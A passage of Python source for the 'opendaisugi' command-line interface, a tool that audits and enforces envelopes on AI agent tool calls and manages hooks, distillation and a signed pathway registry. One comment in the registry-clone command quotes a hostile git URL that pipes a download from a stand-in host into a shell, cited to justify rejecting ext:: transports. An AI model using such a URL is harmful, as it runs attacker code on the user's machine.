"""opendaisugi command-line interface.

One entry: ``daisugi start``. The short top level is Start here / Run / Warden /
Garden / Settings; ``daisugi help --all`` lists every command, including the
hidden operational groups (``lora``, ``release``, ``batch``, ``conformance``,
``registry``, ``hook``, ``mcp``, ``tiers``, ``gardener``) and hidden top-level
commands (``onboard``, ``run``, ``verify``, ``tend``, and others) — nothing is
deleted, hiding only shortens the default view, and a typo of a hidden name
still gets suggested. Read commands take ``--json``; the root takes
``--plain``, ``-q``/``--quiet``, ``-v``/``--verbose``, ``--no-color``. The
warden group uses ``--root`` (``<data home>/warden``); most others take
``--data-dir`` (the data home: ``$OPENDAISUGI_HOME``, else
``$XDG_DATA_HOME/opendaisugi`` when ``~/.opendaisugi`` does not exist, else
``~/.opendaisugi``; see ``opendaisugi.datahome``).
"""

from __future__ import annotations

import asyncio
import json
import os
import shlex
import shutil
import sys
from dataclasses import asdict
from pathlib import Path
from typing import Any, NoReturn

import click
import typer
import yaml

from opendaisugi.approval import default_strategy
from opendaisugi.datahome import data_home
from opendaisugi.defaults import DEFAULT_LOW_STAKES_ENVELOPE
from opendaisugi.exceptions import EnvelopeGenerationError, TaskTooLongError
from opendaisugi.executor import DryRunExecutor, default_executors
from opendaisugi.models import ActionPlan, Envelope
from opendaisugi.parsers import ParseResult, get_parser
from opendaisugi.run_session import RunStatus

app = typer.Typer(
    name="daisugi",
    help="Runtime assurance for agent actions.",
    no_args_is_help=False,
    invoke_without_command=True,  # bare `daisugi` prints the start-here text, not full help
    pretty_exceptions_enable=False,  # a human never gets a rich traceback; see main()
)

_START_HERE = """\
daisugi: a warden that proves each agent action stays inside an envelope, and a garden
of reusable pathways distilled from the work.

Start here
  daisugi start                          warden this directory (audit mode) and watch it
  daisugi start --enforce                the same, but out-of-envelope calls are denied
  daisugi orchestrate "list three risks" run a prompt end to end under a verified plan
  daisugi status                         is this machine ready; what is installed
  daisugi dashboard                      the live view of sessions, verdicts, and cost

More
  daisugi config                         every setting, with its source
  daisugi help --all                     every command, grouped
"""


def _fail(what: str, why: str, fix: str, *, code: int = 1) -> "NoReturn":
    """Print the three-part error and exit. Most important line (the fix) last."""
    typer.echo(what, err=True)
    typer.echo(why, err=True)
    typer.echo(fix, err=True)
    raise typer.Exit(code=code)


def main() -> None:
    """Console entry: one renderer for every OpenDaisugiError.

    ``DAISUGI_DEBUG=1`` re-raises so the traceback shows. Typer's own
    handling of usage errors and Exit is untouched.
    """
    from opendaisugi.exceptions import OpenDaisugiError

    try:
        app()
    except OpenDaisugiError as exc:
        if os.environ.get("DAISUGI_DEBUG") == "1":
            raise
        typer.echo(str(exc).strip() or exc.__class__.__name__, err=True)
        raise SystemExit(1) from exc


def _version_callback(value: bool) -> None:
    # clig.dev: ship --version. Eager so `daisugi --version` short-circuits before
    # any command dispatch and prints just the version to stdout, exit 0.
    if value:
        from opendaisugi import __version__

        typer.echo(__version__)
        raise typer.Exit()


@app.callback()
def _root(
    ctx: typer.Context,
    version: bool = typer.Option(
        False,
        "--version",
        callback=_version_callback,
        is_eager=True,
        help="Show the opendaisugi version and exit.",
    ),
    plain: bool = typer.Option(
        False, "--plain", help="No color, no box drawing; greppable output."
    ),
    quiet: bool = typer.Option(False, "-q", "--quiet", help="Results only; no progress notes."),
    verbose: bool = typer.Option(False, "-v", "--verbose", help="Show tracebacks and detail."),
    no_color: bool = typer.Option(False, "--no-color", help="Disable color (same as NO_COLOR=1)."),
) -> None:
    """Runtime assurance for agent actions."""
    from opendaisugi import console

    if ctx.invoked_subcommand == "install":
        from opendaisugi.port import hand_over

        hand_over(sys.argv, os.environ)

    console.set_mode(
        console.resolve_output(plain=plain, quiet=quiet, verbose=verbose, no_color=no_color)
    )
    if verbose:
        os.environ["DAISUGI_DEBUG"] = "1"
    if ctx.invoked_subcommand is None:
        console.say(_START_HERE.rstrip())
        raise typer.Exit()


def _all_commands_grouped() -> list[tuple[str, list[tuple[str, object]]]]:
    """Every top-level command (hidden included), grouped by its rich_help_panel."""
    from typer.main import get_command

    order = ["Start here", "Run", "Warden", "Garden", "Settings"]
    groups: dict[str, list[tuple[str, object]]] = {}
    for name, cmd in get_command(app).commands.items():
        panel = getattr(cmd, "rich_help_panel", None) or "Other"
        groups.setdefault(panel, []).append((name, cmd))
    panels = sorted(groups, key=lambda p: order.index(p) if p in order else len(order))
    return [(p, sorted(groups[p])) for p in panels]


@app.command("help", rich_help_panel="Start here")
def help_cmd(
    show_all: bool = typer.Option(False, "--all", help="List every command, grouped."),
) -> None:
    """Show the short start-here text, or every command with --all.

    Plain output, not Rich's own --help renderer: --all is meant to be
    greppable, and it lists hidden commands too (Rich's help panels never
    show them, so rendering through get_help() would just be a second,
    drifting source of truth).
    """
    from opendaisugi import console

    if not show_all:
        console.say(_START_HERE.rstrip())
        return
    for panel, commands in _all_commands_grouped():
        console.say(f"{panel}:")
        for name, cmd in commands:
            mark = " (hidden)" if getattr(cmd, "hidden", False) else ""
            console.say(f"  {name:<20}{mark}  {cmd.get_short_help_str(60)}")
            sub = getattr(cmd, "commands", None)
            if sub:
                for sub_name, sub_cmd in sorted(sub.items()):
                    console.say(f"    {name} {sub_name:<16} {sub_cmd.get_short_help_str(52)}")
        console.say("")


journal_app = typer.Typer(
    name="journal",
    help="Inspect and replay journal traces.",
    no_args_is_help=True,
)
app.add_typer(journal_app, name="journal", rich_help_panel="Garden")

from opendaisugi.pando.cli import pando_app  # noqa: E402

app.add_typer(pando_app, name="pando", rich_help_panel="Garden")

from opendaisugi.job.cli import job_app  # noqa: E402

# Hidden until the Go and Rust binaries carry it, so the top-level help is
# the same in every port.
app.add_typer(job_app, name="job", hidden=True)

pathways_app = typer.Typer(
    name="pathways",
    help="Manage compiled pathways.",
    no_args_is_help=True,
)
app.add_typer(pathways_app, name="pathways", rich_help_panel="Garden")

tiers_app = typer.Typer(
    name="tiers",
    help="Tier-0/1/2 routing stats derived from the journal.",
    no_args_is_help=True,
)
app.add_typer(tiers_app, name="tiers", hidden=True)

gardener_app = typer.Typer(
    name="gardener",
    help="Lifecycle management for compiled pathways (prune, merge, status).",
    no_args_is_help=True,
)
app.add_typer(gardener_app, name="gardener", hidden=True)

lora_app = typer.Typer(
    name="lora",
    help="LoRA training-data pipeline (v0.5.0). Emit JSONL from the journal.",
    no_args_is_help=True,
)
app.add_typer(lora_app, name="lora", hidden=True)

conformance_app = typer.Typer(
    name="conformance",
    help=(
        "Multi-client conformance corpus: export recorded cases, run a client "
        "binary against the corpus, benchmark per-case latency. Spec: "
        "docs/spec/conformance.md."
    ),
    no_args_is_help=True,
)
app.add_typer(conformance_app, name="conformance", hidden=True)


@conformance_app.command("export")
def conformance_export_cmd(
    raw_dir: Path = typer.Argument(..., help="Directory of recorded cases-*.jsonl files."),
    out: Path = typer.Option(
        Path("corpus.jsonl"), "--out", help="Deduplicated corpus output path."
    ),
) -> None:
    """Dedupe recorded case lines into a sorted, manifest-pinned corpus."""
    from opendaisugi.conformance import export_corpus

    manifest = export_corpus(raw_dir, out)
    typer.echo(f"corpus: {out}  cases: {manifest['count']}  sha256: {manifest['sha256'][:16]}…")


@conformance_app.command("run")
def conformance_run_cmd(
    corpus: Path = typer.Argument(..., help="Corpus JSONL to feed the client."),
    client: str = typer.Option(
        ..., "--client", help="Client command (shell-quoted), e.g. 'cargo run -q --bin conform'."
    ),
    show: int = typer.Option(10, "--show", help="Max mismatches to print."),
) -> None:
    """Differential run: feed every case to a client, compare verdicts, exit 1 on any mismatch."""
    import shlex

    from opendaisugi.conformance import ClientError, run_corpus

    try:
        report = run_corpus(corpus, shlex.split(client))
    except ClientError as e:
        typer.echo(f"client error: {e}", err=True)
        raise typer.Exit(code=2) from e
    typer.echo(f"{report.matched}/{report.total} matched")
    if report.mismatches:
        for m in report.mismatches[:show]:
            typer.echo(f"  mismatch {m.case_id} ({m.kind}):")
            typer.echo(f"    expected: {m.expected}")
            typer.echo(f"    got:      {m.got}")
        if len(report.mismatches) > show:
            typer.echo(f"  … and {len(report.mismatches) - show} more")
        raise typer.Exit(code=1)


@conformance_app.command("bench")
def conformance_bench_cmd(
    corpus: Path = typer.Argument(..., help="Corpus JSONL to time."),
    repeat: int = typer.Option(1, "--repeat", help="Passes over the corpus."),
    client: str = typer.Option(
        None,
        "--client",
        help="Client command to benchmark over the pipe; omit for the in-process oracle.",
    ),
) -> None:
    """Per-case latency percentiles over the corpus (oracle in-process, or a client pipe)."""
    import shlex

    from opendaisugi.conformance import bench_corpus

    stats = bench_corpus(corpus, repeat=repeat, client_cmd=shlex.split(client) if client else None)
    typer.echo(
        f"cases={stats.n_cases} repeat={stats.repeat} "
        f"p50={stats.p50_ms:.3f}ms p95={stats.p95_ms:.3f}ms p99={stats.p99_ms:.3f}ms "
        f"throughput={stats.cases_per_s:.0f} cases/s"
    )


@conformance_app.command("serve")
def conformance_serve_cmd() -> None:
    """Speak the wire protocol as the Python oracle: case JSON in on stdin, verdict out."""
    from opendaisugi.conformance import main as conformance_main

    conformance_main()


mcp_app = typer.Typer(
    name="mcp",
    help="Run openDaisugi as an MCP server for Claude Code / OpenClaw / any MCP client.",
    no_args_is_help=True,
)
app.add_typer(mcp_app, name="mcp", hidden=True)

hook_app = typer.Typer(
    name="hook",
    help="Passive hook surface — capture tool calls into local JSONL for distillation.",
    no_args_is_help=True,
)
app.add_typer(hook_app, name="hook", hidden=True)

warden_app = typer.Typer(
    name="warden",
    help="The warden watches each tool call and records it. With --mode enforce it also "
    "stops calls outside the registered envelope.",
    no_args_is_help=True,
)
app.add_typer(warden_app, name="warden", rich_help_panel="Warden")

router_app = typer.Typer(
    name="router",
    help="The router: a local proxy in front of your model provider. It answers repeated "
    "turns from the garden and sends the rest on, by routing mode (rules, switchyard, knn, "
    "model, off).",
    no_args_is_help=True,
)
app.add_typer(router_app, name="router", rich_help_panel="Router")

graft_app = typer.Typer(
    name="graft",
    help="Install, show and remove the warden's graft rule for large reads.",
    no_args_is_help=True,
)
app.add_typer(graft_app, name="graft", hidden=True)

rank_app = typer.Typer(
    name="rank",
    help="Rank N attempts at one task, record the choice, and review it later.",
    no_args_is_help=True,
)
app.add_typer(rank_app, name="rank", hidden=True)
rank_record_app = typer.Typer(
    name="record",
    help="Record the owner's answer on a card. Only the owner runs these.",
    no_args_is_help=True,
)
rank_app.add_typer(rank_record_app, name="record")

tree_app = typer.Typer(
    name="tree",
    help="The delegation tree: prove each edge, keep the budgets, ask the operator.",
    no_args_is_help=True,
)
app.add_typer(tree_app, name="tree", hidden=True)

agent_profiles_app = typer.Typer(
    name="agent-profiles",
    help="The operator's agent profiles.",
    no_args_is_help=True,
)
app.add_typer(agent_profiles_app, name="agent-profiles", hidden=True)

registry_app = typer.Typer(
    name="registry",
    help="Git-backed shared pathway registry (v0.25+).",
    no_args_is_help=True,
)
app.add_typer(registry_app, name="registry", hidden=True)

release_app = typer.Typer(
    name="release",
    help="Sign and verify release artifacts (roadmap Stage 7). Reuses the "
    "ed25519 signer registry — one trust root, not a second.",
    no_args_is_help=True,
)
app.add_typer(release_app, name="release", hidden=True)

batch_app = typer.Typer(
    name="batch",
    help="Within-instance batch compilation (roadmap Stage 9) — prove a declared "
    "batch's footprint (F ⊆ envelope) before any iteration, fail-closed.",
    no_args_is_help=True,
)
app.add_typer(batch_app, name="batch", hidden=True)

coppice_app = typer.Typer(
    name="coppice",
    help="Drive panes on the floor: spawn, read, prompt, wait, close, attach.",
    no_args_is_help=True,
)
app.add_typer(coppice_app, name="coppice", hidden=True)

willow_app = typer.Typer(
    name="willow",
    help="Willow BFT hash-graph CRDT rooms for multi-human and multi-model sync.",
    no_args_is_help=True,
)
app.add_typer(willow_app, name="willow", rich_help_panel="Garden")
room_app = willow_app
app.add_typer(room_app, name="room", hidden=True)


_DECOMPOSE_OPT = typer.Option(
    None,
    "--allow-shell-decomposition/--no-allow-shell-decomposition",
    help="Let the envelope admit compound shell (ADR-0010): 'a && b' and pipes are "
    "parsed with a real bash grammar and EVERY head is checked against the "
    "allowlist, instead of the blanket metacharacter rejection. Needs the "
    "opendaisugi shell extra (tree-sitter-bash); substitution, redirection, "
    "non-literal heads and wrappers are still rejected. Unset reads the "
    "shell_allow_decomposition default from config.yaml (off unless you set it).",
)


def _resolve_decompose(flag: bool | None, config_path: Path) -> bool:
    """One opt-in, one persisted default, one per-run override.

    The flag wins in BOTH directions when given, so a run can decline a default
    it inherited; unset falls back to config.yaml, which is the only channel
    that reaches `hook auto-tend` (cron and a detached spawn — no argv, and
    stdout on DEVNULL).
    """
    if flag is not None:
        return flag
    from opendaisugi.config import load_config

    return load_config(config_path).shell_allow_decomposition


def _warn_if_decomposition_unusable(allow: bool) -> None:
    """Say plainly when an opt-in this box can't honour was just written.

    With the field True and the parser absent the verifier fails closed, so an
    operator who enables decomposition to *stop* being denied would instead be
    denied with a different reason. Warn and proceed — the envelope may travel
    to a box that has the extra.
    """
    if not allow:
        return
    from opendaisugi.shell_decompose import parser_available

    if parser_available():
        return
    typer.echo(
        "WARNING: shell decomposition is ON in this envelope, but the bash "
        "grammar isn't installed on this machine — every compound command will "
        "be DENIED (fail-closed) until you run: uv add 'opendaisugi[shell]'"
    )


def _resolve_registry_keys(
    private_key_path: Path | None,
    public_key_path: Path | None,
) -> tuple[str | None, str | None]:
    """Read base64 ed25519 keypair from disk paths, or return (None, None)."""
    priv = private_key_path.read_text(encoding="utf-8").strip() if private_key_path else None
    pub = public_key_path.read_text(encoding="utf-8").strip() if public_key_path else None
    return priv, pub


@registry_app.command("init")
def registry_init_cmd(
    git_url: str = typer.Argument(..., help="Git URL of the team registry repo."),
    clone_to: Path = typer.Option(
        data_home() / "registry",
        "--clone-to",
        help="Local clone directory.",
    ),
) -> None:
    """Clone a registry repo to a local directory.

    Subsequent commands (``pull``, ``publish``, ``status``) operate on
    the local clone. Idempotent — if the clone already exists, this is
    a no-op.
    """
    import subprocess

    # git interprets ext::/fd:: transport URLs by RUNNING A COMMAND at clone time —
    # a registry URL pasted from a teammate/wiki could be `ext::sh -c "curl evil|sh"`.
    # Reject the command-executing transports with a clear message...
    if git_url.startswith(("ext::", "fd::")):
        typer.echo(
            f"refusing registry URL {git_url!r}: the git ext::/fd:: transports "
            f"execute a command and are not allowed.",
            err=True,
        )
        raise typer.Exit(code=2)
    if clone_to.exists() and (clone_to / ".git").exists():
        typer.echo(f"already cloned at {clone_to}")
        return
    clone_to.parent.mkdir(parents=True, exist_ok=True)
    typer.echo(f"cloning {git_url} → {clone_to}")
    # ...and enforce the allowed protocols in git itself (covers submodules and
    # any transport we didn't lexically anticipate).
    # An inherited GIT_* variable (GIT_DIR, GIT_CONFIG_*, GIT_SSH_COMMAND...)
    # must not change what the clone does, so none is passed on.
    from opendaisugi.git_pathway_store import git_env

    env = {**git_env(), "GIT_ALLOW_PROTOCOL": "https:http:ssh:git:file"}
    subprocess.run(["git", "clone", git_url, str(clone_to)], check=True, env=env)
    typer.echo(f"clone ready at {clone_to}")


@registry_app.command("pull")
def registry_pull_cmd(
    repo_path: Path = typer.Option(
        data_home() / "registry",
        "--repo-path",
    ),
    require_signed: bool = typer.Option(
        True,
        "--require-signed/--allow-unsigned",
        help="Refuse bundles without a valid signature from a trusted signer.",
    ),
) -> None:
    """git pull and materialize new pathway bundles into the local cache."""
    from opendaisugi.git_pathway_store import GitPathwayStore

    store = GitPathwayStore(repo_path=repo_path, require_signed=require_signed)
    n = store.pull()
    typer.echo(f"pulled; {n} new pathway(s) cached")


@registry_app.command("publish")
def registry_publish_cmd(
    pathway_id: str = typer.Argument(..., help="Local pathway id to publish."),
    repo_path: Path = typer.Option(
        data_home() / "registry",
        "--repo-path",
    ),
    private_key: Path = typer.Option(
        ...,
        "--private-key",
        help="Path to a base64 ed25519 private key file.",
    ),
    public_key: Path = typer.Option(
        ...,
        "--public-key",
        help="Path to a base64 ed25519 public key file.",
    ),
    publisher: str = typer.Option(
        "opendaisugi-instance",
        "--publisher",
        help="Human-readable publisher id stamped on the bundle.",
    ),
    push: bool = typer.Option(True, "--push/--no-push"),
    data_dir: Path = typer.Option(
        data_home(),
        "--data-dir",
    ),
) -> None:
    """Sign + commit + push a local pathway as a bundle to the registry."""
    from opendaisugi.git_pathway_store import GitPathwayStore
    from opendaisugi.pathway_store import PathwayStore

    priv, pub = _resolve_registry_keys(private_key, public_key)
    local = PathwayStore(data_dir / "pathways.db")
    pathway = next((p for p in local.list_all() if p.id == pathway_id), None)
    if pathway is None:
        typer.echo(f"error: no pathway {pathway_id} in local store", err=True)
        raise typer.Exit(code=1)
    from opendaisugi.pathway_public import NotPublicError, active_public_copy

    try:
        pathway = active_public_copy(pathway)
    except NotPublicError as exc:
        typer.echo(f"error: {exc}", err=True)
        raise typer.Exit(code=1) from None
    store = GitPathwayStore(
        repo_path=repo_path,
        private_key_b64=priv,
        public_key_b64=pub,
        publisher=publisher,
    )
    bundle_hash = store.publish(pathway, push=push)
    typer.echo(bundle_hash)


@registry_app.command("status")
def registry_status_cmd(
    repo_path: Path = typer.Option(
        data_home() / "registry",
        "--repo-path",
    ),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show the local clone's diagnostic info."""
    from opendaisugi.git_pathway_store import GitPathwayStore

    store = GitPathwayStore(repo_path=repo_path)
    s = store.status()
    if json_output:
        typer.echo(json.dumps(s))
        return
    for k, v in s.items():
        typer.echo(f"  {k}: {v}")


@registry_app.command("pull-and-tend")
def registry_pull_and_tend_cmd(
    repo_path: Path = typer.Option(
        data_home() / "registry",
        "--repo-path",
    ),
    data_dir: Path = typer.Option(
        data_home(),
        "--data-dir",
    ),
) -> None:
    """Cron-friendly: pull new bundles from the registry, then run tend.

    Pairs with ``daisugi hook auto-tend`` to fully close the
    captures → traces → distillation → publish-eligible-pathways loop
    on every team instance.
    """
    import asyncio

    from opendaisugi.git_pathway_store import GitPathwayStore

    store = GitPathwayStore(repo_path=repo_path)
    n_pulled = store.pull()
    typer.echo(f"pulled; {n_pulled} new pathway(s) cached")

    from opendaisugi import Daisugi

    d = Daisugi(data_dir=data_dir)
    try:
        report = asyncio.run(d.tend())
        typer.echo(
            f"tend: created={report.created} updated={report.updated} skipped={report.skipped}"
        )
    except Exception as exc:
        typer.echo(f"tend failed: {type(exc).__name__}: {exc}", err=True)


@hook_app.command("record")
def hook_record_cmd(
    captures_root: Path = typer.Option(
        data_home() / "captures",
        "--captures-root",
    ),
    fmt: str = typer.Option(
        "claude",
        "--format",
        help="Host runtime stdout contract: claude | codex | hermes | openclaw.",
    ),
    event: str = typer.Option(
        "pre_tool_use",
        "--event",
        help="Which host hook this is wired to: pre_tool_use (default, records "
        "the tool call) | stop (session went idle) | notification (a "
        "permission prompt or an idle-prompt notification) | subagent_start "
        "| subagent_stop, which report a subagent row under the pane in coppice.",
    ),
) -> None:
    """Read a hook payload from stdin, record it, return the host's continue contract.

    Designed to be wired into Claude Code's PreToolUse hook, Hermes'
    shell-hook surface, OpenClaw's before_tool_call plugin, or any other host
    that emits JSON to stdin and reads JSON from stdout. Never blocks — even
    malformed input results in the host's allow contract so the runtime is
    never disrupted. ``--format`` selects which allow/continue shape to emit.
    ``--event stop`` and ``--event notification`` report floor state
    (idle/blocked) instead of recording a tool call (spec-01).
    ``--event subagent_start`` and ``--event subagent_stop`` report a
    subagent to coppice as a read only child row.
    """
    if event not in ("pre_tool_use", "stop", "notification", "subagent_start", "subagent_stop"):
        # Whole-branch review, minor 1: any other string used to fall
        # through silently to the pre_tool_use path (recording nothing
        # useful, reporting no error) — a typo like --event Stop
        # (capitalized) looked wired but did nothing.
        typer.echo(
            "Error: --event must be one of pre_tool_use, stop, notification, "
            "subagent_start, subagent_stop.",
            err=True,
        )
        raise typer.Exit(code=1)

    import sys

    from opendaisugi.hook import record_and_contract, record_lifecycle_event

    try:
        raw = sys.stdin.buffer.read()
    except Exception:
        raw = b""
    if event in ("stop", "notification", "subagent_start", "subagent_stop"):
        typer.echo(
            record_lifecycle_event(
                raw,
                event=event,
                fmt=fmt,
                sessions_root=captures_root.parent / "sessions",
            )
        )
        return
    # record_and_contract never raises and always returns the host allow contract.
    typer.echo(record_and_contract(raw, root=captures_root, fmt=fmt))


@hook_app.command("report")
def hook_report_cmd(
    pane: str = typer.Option(None, "--pane", help="Pane id to stamp onto the event, if known."),
    root: Path = typer.Option(
        data_home() / "warden",
        "--root",
        help="Warden data root — where the session tree this event appends to lives.",
    ),
) -> None:
    """Read one PaneStateEvent JSON line from stdin and deliver it.

    For a headless adapter or an in-process extension (the pi extension,
    the OpenCode plugin — specs 04/05) that cannot speak to the warden
    directly. Downgrades a claimed 'warden' or 'operator' source to
    'headless' — only the warden process itself may speak as the warden.
    Exits 0 once stdin parses to a valid event; exits 1 with the
    validation message on stderr for anything malformed.
    """
    import sys

    from opendaisugi._state_report import hook_report_argv

    try:
        raw = sys.stdin.buffer.read()
    except Exception:
        raw = b""
    argv = ["--root", str(root)]
    if pane:
        argv += ["--pane", pane]
    out = hook_report_argv(argv, raw)
    if out.stdout:
        typer.echo(out.stdout)
    if out.stderr:
        typer.echo(out.stderr, err=True)
    raise typer.Exit(code=out.exit_code)


@hook_app.command("list")
def hook_list_cmd(
    captures_root: Path | None = typer.Option(
        None,
        "--captures-root",
        help="Read this one directory only. Default: <data>/captures, then <data>/warden/captures.",
    ),
    data_dir: Path = typer.Option(
        data_home(),
        "--data-dir",
    ),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """List captured sessions with call counts."""
    from opendaisugi.hook import capture_roots, list_sessions_in

    roots = [captures_root] if captures_root is not None else capture_roots(data_dir)
    sessions = list_sessions_in(roots)
    if json_output:
        typer.echo(json.dumps(sessions))
        return
    if not sessions:
        typer.echo("(no captured sessions)")
        return
    show_root = len({s["root"] for s in sessions}) > 1
    typer.echo(f"{'session_id':40s}  {'calls':>6s}  last_at" + ("  root" if show_root else ""))
    for s in sessions:
        line = f"{s['session_id']:40s}  {s['calls']:>6d}  {s.get('last_at', '')}"
        typer.echo(line + (f"  {s['root']}" if show_root else ""))


@hook_app.command("to-trace")
def hook_to_trace_cmd(
    session_id: str = typer.Argument(..., help="Captured session id (filename stem)."),
    captures_root: Path | None = typer.Option(
        None,
        "--captures-root",
        help="Read this one directory only. Default: <data>/captures, then <data>/warden/captures.",
    ),
    data_dir: Path = typer.Option(
        data_home(),
        "--data-dir",
    ),
    task: str = typer.Option(
        None,
        "--task",
        help="Override the task description; default uses the session id.",
    ),
    allow_shell_decomposition: bool | None = _DECOMPOSE_OPT,
) -> None:
    """Convert a captured session into a journal trace.

    Synthesizes a permissive envelope from observed tool heads/paths,
    builds an ActionPlan from the captured calls, runs verify(), and
    appends a Trace to the journal. The trace then feeds normal
    ``daisugi tend`` distillation.
    """
    from opendaisugi.hook import capture_roots, captures_to_trace, find_capture
    from opendaisugi.journal import Journal

    roots = [captures_root] if captures_root is not None else capture_roots(data_dir)
    session_jsonl = find_capture(session_id, roots)
    if session_jsonl is None:
        searched = ", ".join(str(r / f"{session_id}.jsonl") for r in roots)
        typer.echo(f"error: no capture at {searched}", err=True)
        raise typer.Exit(code=1)
    decompose = _resolve_decompose(allow_shell_decomposition, data_dir / "config.yaml")
    journal = Journal(data_dir=data_dir)
    trace_id = captures_to_trace(
        session_jsonl, journal, task=task, allow_shell_decomposition=decompose
    )
    journal.mark_session_converted(session_id, trace_id)
    typer.echo(trace_id)


@hook_app.command("auto-tend")
def hook_auto_tend_cmd(
    captures_root: Path | None = typer.Option(
        None,
        "--captures-root",
        help="Read this one directory only. Default: <data>/captures, then <data>/warden/captures.",
    ),
    data_dir: Path = typer.Option(
        data_home(),
        "--data-dir",
    ),
    min_interval_s: int = typer.Option(
        3600,
        "--min-interval",
        help="Skip if last auto-tend was newer than this many seconds.",
    ),
    force: bool = typer.Option(
        False,
        "--force",
        help="Ignore the min-interval check.",
    ),
    skip_distill: bool = typer.Option(
        False,
        "--skip-distill",
        help="Convert captures-to-traces but don't run tend afterwards.",
    ),
    allow_shell_decomposition: bool | None = _DECOMPOSE_OPT,
) -> None:
    """Close the captures→traces→distillation loop in one cron-friendly call.

    For every captured session not already converted, runs `to-trace`. If any
    new traces land, runs ``Daisugi.tend()``. A min-interval check (default
    1h) prevents wasteful re-runs; --force overrides. Designed for cron /
    systemd timers / Claude `/loop` skill invocations. `daisugi install` sets
    up a nightly timer that runs it.

    The thesis-3 reproduction loop is closed by this command. Without it,
    captures accumulate but distillation never sees them.
    """
    import time

    from opendaisugi.config import auto_tend_enabled, load_config
    from opendaisugi.hook import (
        capture_roots,
        captures_to_traces,
        is_placeholder_task,
        list_sessions_in,
    )
    from opendaisugi.journal import Journal

    # Consent check: background distillation runs only when the user opted in
    # (`daisugi install`). --force tends once regardless, for a manual run.
    if not force and not auto_tend_enabled(load_config(data_dir / "config.yaml")):
        typer.echo(
            "skipped: background distillation is off. Run `daisugi install` to "
            "opt in, or pass --force to tend once anyway."
        )
        return

    stamp_file = data_dir / ".hook-auto-tend-last-run"
    now = time.time()
    last_run = 0.0
    if stamp_file.exists():
        try:
            import math as _math

            parsed = float(stamp_file.read_text(encoding="utf-8").strip())
            if _math.isfinite(parsed) and parsed <= now + 86400:
                last_run = parsed
        except (OSError, UnicodeDecodeError, ValueError):
            last_run = 0.0
    if not force and (now - last_run) < min_interval_s:
        typer.echo(
            f"skipped: last run {int(now - last_run)}s ago "
            f"(< --min-interval={min_interval_s}); use --force to override"
        )
        return

    decompose = _resolve_decompose(allow_shell_decomposition, data_dir / "config.yaml")
    journal = Journal(data_dir=data_dir)
    roots = [captures_root] if captures_root is not None else capture_roots(data_dir)
    # Primary root first: list_sessions_in keeps the first copy of a session id.
    sessions = list_sessions_in(roots)
    converted: list[str] = []
    for s in sessions:
        sid = s["session_id"]
        # A session converted whole, with the placeholder task, is converted
        # again once its transcript gives the prompts to cut it at.
        redo = False
        if journal.is_session_converted(sid):
            task = journal.converted_task(sid)
            if task is None or not is_placeholder_task(task):
                continue
            redo = True
        session_jsonl = Path(s["root"]) / f"{sid}.jsonl"
        try:
            trace_ids = captures_to_traces(
                session_jsonl, journal, allow_shell_decomposition=decompose, only_cut=redo
            )
        except ValueError as exc:
            if not redo:
                typer.echo(f"  skipped {sid}: {exc}", err=True)
            continue
        if not trace_ids:
            continue
        journal.mark_session_converted(sid, trace_ids[-1])
        converted.append(trace_ids[-1])
        typer.echo(f"  converted {sid} → {', '.join(trace_ids)}")

    typer.echo(f"converted {len(converted)} sessions")

    if not skip_distill:
        _auto_tend_stages(data_dir, force=force)

    data_dir.mkdir(parents=True, exist_ok=True)
    stamp_file.write_text(f"{now}")


def _auto_tend_stages(data_dir: Path, *, force: bool) -> None:
    """The tend after the conversions, staged. A local model only,
    unless the person said yes to paid; a dry pass that calls no model; and
    no tend again after a run that kept nothing, until new traces arrive.
    --force does not lift the paid rule, only the stop."""
    from opendaisugi import auto_tend
    from opendaisugi.config import load_config

    choice = auto_tend.tend_model(load_config(data_dir / "config.yaml"), data_dir)
    if choice is None:
        typer.echo(
            "tend waits: no local model is set up, and paid Claude is off. Set one up "
            "with `daisugi tiers setup`, or set auto_tend_model in config.yaml."
        )
        return
    try:
        traces = auto_tend.trace_count(data_dir)
        if not force and auto_tend.kept_nothing_at(data_dir) == traces:
            typer.echo("tend skipped: no new traces since a run that kept nothing")
            return
        groups = auto_tend.dry_pass(data_dir, choice)
        if groups == 0:
            typer.echo("dry run: nothing to distil")
            auto_tend.record_outcome(data_dir, traces, 0)
            return
        typer.echo(f"dry run: {groups} group(s) to distil; tending on {choice.model}")
        with auto_tend.pinned(auto_tend.model_env(choice)):
            out = auto_tend.full_pass(data_dir, choice)
    except Exception as exc:
        typer.echo(f"tend failed: {type(exc).__name__}: {exc}", err=True)
        return
    typer.echo(f"tend: created={out.created} updated={out.updated} skipped={out.skipped}")
    auto_tend.record_outcome(data_dir, traces, out.created + out.updated)


# What `install --enforce` says when no envelope is registered.
ENFORCE_NEEDS_POLICY = (
    "Enforce needs a policy first. Run: daisugi warden init --workspace DIR "
    "for a starter envelope, then this command again. "
    "Or run: daisugi install (audit mode records every call and blocks only what breaks a standing rule)"
)

_WARDEN_ROOT_OPT = typer.Option(
    data_home() / "warden",
    "--root",
    help="Warden state directory (envelopes, audit log, disarm marker).",
)


@warden_app.command("init")
def warden_init_cmd(
    workspace: Path = typer.Option(
        Path.cwd,
        "--workspace",
        help="The directory the session may read/write (default: cwd).",
    ),
    session: str | None = typer.Option(None, "--session"),
    root: Path = _WARDEN_ROOT_OPT,
    force: bool = typer.Option(
        False,
        "--force",
        help="Overwrite an existing envelope — regenerates from scratch, so any "
        "hand-tuning you did is discarded.",
    ),
    allow_shell_decomposition: bool | None = _DECOMPOSE_OPT,
) -> None:
    """Generate and register a reviewable starter envelope for this session.

    The answer to "where does the envelope come from?" for a session you are
    already running: a tight, sane default (read/write the workspace, a
    conservative shell allowlist, no network) that you then review and adjust.
    It is a starting point, not a finished policy — run audit mode and
    `daisugi warden report` to tune it.
    """
    from opendaisugi._state_files import StateWriteRefused
    from opendaisugi.hook import _safe_session_id
    from opendaisugi.warden import _envelopes_dir, register_envelope, starter_envelope

    decompose = _resolve_decompose(allow_shell_decomposition, root.parent / "config.yaml")
    name = session or "default"
    # The file register_envelope writes: the session id made safe, so the
    # check never looks at one path and the write lands on another.
    target = _envelopes_dir(root) / f"{_safe_session_id(session) if session else 'default'}.json"
    if target.exists() and not force:
        typer.echo(
            f"an envelope for '{name}' is already registered at {target}; "
            f"pass --force to overwrite",
            err=True,
        )
        raise typer.Exit(code=1)
    ws = workspace.resolve()
    try:
        path = register_envelope(
            starter_envelope(ws, allow_shell_decomposition=decompose),
            session_id=session,
            root=root,
        )
